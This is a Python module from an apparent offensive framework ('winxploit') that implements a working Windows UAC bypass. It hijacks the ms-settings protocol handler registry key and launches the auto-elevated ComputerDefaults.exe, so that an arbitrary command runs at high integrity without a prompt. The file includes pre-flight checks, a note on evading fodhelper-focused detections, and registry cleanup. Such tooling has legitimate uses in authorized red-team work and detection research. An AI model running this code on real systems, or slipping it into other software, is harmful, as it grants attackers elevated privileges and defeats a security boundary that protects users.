"""
winxploit.modules.escalation.uac.computerdefaults - ComputerDefaults UAC Bypass
=================================================================================

Bypasses UAC by abusing the ``ComputerDefaults.exe`` auto-elevated binary.

``ComputerDefaults.exe`` is a Microsoft-signed binary that auto-elevates.
Similar to ``fodhelper.exe``, it queries the ``ms-settings`` protocol
handler from ``HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command``.

By hijacking this HKCU registry key, the attacker's payload executes
with **high integrity** when ``ComputerDefaults.exe`` is launched.

This bypass uses the same registry key as the fodhelper bypass but
triggers via a different auto-elevated binary, which may evade
signature-based detections targeting fodhelper specifically.

Attack flow:
    1. Create ``HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command``
       with the payload as the ``(Default)`` value.
    2. Set ``DelegateExecute`` to an empty string.
    3. Launch ``ComputerDefaults.exe``.
    4. The binary reads the hijacked ms-settings handler and executes
       the payload with high integrity.
    5. Cleanup: delete the registry keys.

Prerequisites:
    - User must be in the local Administrators group.
    - Current integrity level must be Medium.
    - UAC not set to Always Notify.

Compatible OS: Windows 10, Windows 11

MITRE ATT&CK: T1548.002 (Abuse Elevation Control Mechanism:
               Bypass User Account Control)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_REG_KEY = r"HKCU\Software\Classes\ms-settings\Shell\Open\command"
_DELEGATE_EXECUTE = "DelegateExecute"

# Multi-locale integrity level patterns for whoami /groups output
_HIGH_INTEGRITY = (
    "high mandatory level",
    "hohe verbindlichkeitsstufe",
    "niveau obligatoire élevé",
    "nivel obligatorio alto",
)
_MEDIUM_INTEGRITY = (
    "medium mandatory level",
    "mittlere verbindlichkeitsstufe",
    "niveau obligatoire moyen",
    "nivel obligatorio medio",
)
_SYSTEM_INTEGRITY = (
    "system mandatory level",
    "systemverbindlichkeitsstufe",
    "niveau obligatoire système",
    "nivel obligatorio del sistema",
)


class ComputerDefaultsBypass(BaseModule):
    """Bypass UAC using ``ComputerDefaults.exe`` ms-settings protocol
    handler hijack to execute a command with high integrity.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/uac/computerdefaults"
    description = (
        "UAC bypass via ComputerDefaults.exe ms-settings protocol handler "
        "hijack (high integrity execution without UAC prompt)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1548/002/",
        "https://github.com/L3cr0f/DccwBypassUAC",
    ]
    mitre_attack = ["T1548.002"]
    target_os = ["Windows 10", "Windows 11"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Registry key creation under HKCU\\Software\\Classes\\ms-settings",
        "Process creation (ComputerDefaults.exe, payload)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    _registry_created: bool

    def __init__(self) -> None:
        self._registry_created = False
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute with high integrity",
            option_type=OptionType.STRING,
            required=True,
            default="cmd.exe /c whoami > C:\\Windows\\Temp\\uac_bypass.txt",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for the ComputerDefaults UAC bypass."""
        try:
            checks_passed, details = await self._preflight_checks(session)
            if not checks_passed:
                return CheckResult.not_vulnerable(details=details)

            # Verify ComputerDefaults.exe exists
            stdout, _, rc = await self._exec(
                session,
                'if exist "C:\\Windows\\System32\\ComputerDefaults.exe" '
                "(echo EXISTS) else (echo MISSING)",
            )
            if "MISSING" in stdout:
                return CheckResult.not_vulnerable(
                    details="ComputerDefaults.exe not found on the system",
                )

            # ComputerDefaults uses the same ms-settings handler as fodhelper.
            # Check for Windows 11 22H2+ (build >= 22621) where ms-settings
            # handler hijack was patched.
            stdout, _, rc = await self._exec(
                session,
                'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" '
                '/v CurrentBuildNumber',
            )
            if rc == 0 and stdout:
                match = re.search(r"CurrentBuildNumber\s+REG_SZ\s+(\d+)", stdout)
                if match:
                    build = int(match.group(1))
                    if build >= 22621:
                        return CheckResult.not_vulnerable(
                            details="ms-settings handler hijack patched in Windows 11 22H2+"
                        )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=details,
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the ComputerDefaults UAC bypass."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  UAC Bypass -- ComputerDefaults.exe")
        output_lines.append("=" * 70)
        output_lines.append("")

        command = sanitize_command_arg(self.get_option("COMMAND"))

        try:
            # Pre-flight
            output_lines.append("[*] Running pre-flight checks ...")
            passed, details = await self._preflight_checks(session)
            if not passed:
                return ModuleResult.failure(
                    error=f"Pre-flight check failed: {details}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] {details}")
            output_lines.append("")

            # Step 1: Create registry key with payload
            output_lines.append("[*] Setting up ms-settings protocol handler hijack ...")
            output_lines.append(f"[*] Registry key: {_REG_KEY}")
            output_lines.append(f"[*] Payload: {command}")

            # Set (Default) value to payload
            _, stderr, rc = await self._exec(
                session,
                f'reg add "{_REG_KEY}" /ve /t REG_SZ /d "{command}" /f',
            )
            if rc != 0:
                return ModuleResult.failure(
                    error=f"Failed to set registry default value: {stderr.strip()}",
                    output="\n".join(output_lines),
                )

            # Set DelegateExecute to empty string
            _, stderr, rc = await self._exec(
                session,
                f'reg add "{_REG_KEY}" /v {_DELEGATE_EXECUTE} /t REG_SZ /d "" /f',
            )
            if rc != 0:
                return ModuleResult.failure(
                    error=f"Failed to set DelegateExecute: {stderr.strip()}",
                    output="\n".join(output_lines),
                )

            self._registry_created = True
            output_lines.append("[+] Registry keys configured")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=_REG_KEY,
                    action=ArtifactAction.CREATED,
                    cleanup_command=r'reg delete "HKCU\Software\Classes\ms-settings" /f',
                    description="ms-settings protocol handler hijack for UAC bypass",
                )
            )
            output_lines.append("")

            # Step 2: Launch ComputerDefaults.exe
            output_lines.append(
                "[*] Launching ComputerDefaults.exe (auto-elevated) ..."
            )
            stdout, stderr, rc = await self._exec(
                session,
                "cmd.exe /c start /b ComputerDefaults.exe",
            )

            await self._exec(session, "ping -n 3 127.0.0.1 >nul")

            output_lines.append("[+] ComputerDefaults.exe launched")
            output_lines.append("[+] Payload should execute with high integrity")
            output_lines.append("")

            # Step 3: Verify
            if "uac_bypass.txt" in command:
                stdout, _, rc = await self._exec(
                    session,
                    "type C:\\Windows\\Temp\\uac_bypass.txt 2>nul",
                )
                if rc == 0 and stdout.strip():
                    output_lines.append(
                        f"[+] Verification: command ran as {stdout.strip()}"
                    )
                else:
                    output_lines.append(
                        "[*] Verification file not found"
                    )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ComputerDefaults bypass execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  UAC BYPASS COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "bypass_method": "computerdefaults",
                "registry_key": _REG_KEY,
                "command": command,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1548.002"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the ms-settings registry hijack."""
        if self._registry_created:
            _, _, rc = await self._exec(
                session,
                r'reg delete "HKCU\Software\Classes\ms-settings" /f',
            )
            return rc == 0
        return True

    # ======================================================================
    # Pre-flight checks
    # ======================================================================

    async def _preflight_checks(
        self, session: Any
    ) -> tuple[bool, str]:
        """Run standard UAC bypass pre-flight checks."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0 or not stdout:
            return False, "Unable to enumerate group membership"

        if "S-1-5-32-544" not in stdout:
            return False, "Current user is not in the local Administrators group"

        lower = stdout.lower()
        if any(kw in lower for kw in _HIGH_INTEGRITY):
            return False, "Already running with High integrity"
        if any(kw in lower for kw in _SYSTEM_INTEGRITY):
            return False, "Already running as SYSTEM"

        integrity = "Medium" if any(kw in lower for kw in _MEDIUM_INTEGRITY) else "Unknown"

        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\'
            'Policies\\System" /v ConsentPromptBehaviorAdmin',
        )
        consent_level = -1
        if rc == 0 and stdout:
            match = re.search(r"ConsentPromptBehaviorAdmin\s+REG_DWORD\s+0x(\w+)", stdout)
            if match:
                consent_level = int(match.group(1), 16)

        if consent_level == 2:
            return False, "ConsentPromptBehaviorAdmin=2 (Always Notify)"

        details = (
            f"Prerequisites met: Administrators member, "
            f"{integrity} integrity, consent_level={consent_level}"
        )

        return True, details

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
